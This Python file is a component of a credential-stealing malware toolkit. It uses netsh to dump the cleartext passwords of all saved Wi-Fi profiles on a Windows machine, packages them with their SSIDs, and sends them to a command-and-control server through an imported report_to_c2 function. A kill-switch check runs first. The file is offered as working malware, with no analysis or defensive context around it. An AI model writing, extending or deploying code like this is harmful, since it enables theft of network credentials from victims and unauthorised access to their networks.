# wifi_stealer.py
import sys
from payloads.core_utils import run, report_to_c2, CENTRAL_SERVER, SYSTEM
from typing import List, Tuple

def steal_wifi_windows() -> List[Tuple[str, str]]:
    result = []
    out = run(["netsh", "wlan", "show", "profiles"])
    profiles = [line.split(":", 1)[1].strip() for line in out.splitlines() if "All User Profile" in line]
    for ssid in profiles:
        out = run(["netsh", "wlan", "show", "profile", f"name={ssid}", "key=clear"])
        pwd = next((line.split(":", 1)[1].strip() for line in out.splitlines() if "Key Content" in line), "")
        if pwd:
            result.append((ssid, pwd))
    return result

def steal_wifi() -> List[Tuple[str, str]]:
    if SYSTEM == "windows":
        return steal_wifi_windows()
    # Add Linux/macOS if needed
    return []

def run_stealer():
    from payloads.killswitch import check_kill_switch
    if check_kill_switch():
        sys.exit(0)
    
    wifi = steal_wifi()
    if wifi:
        payload = {"wifi": [{"ssid": s, "pass": p} for s, p in wifi]}
        report_to_c2(payload)

        print("[WiFi] Credentials exfiltrated")
    else:
        print("[WiFi] No credentials found")

if __name__ == "__main__":
    run_stealer()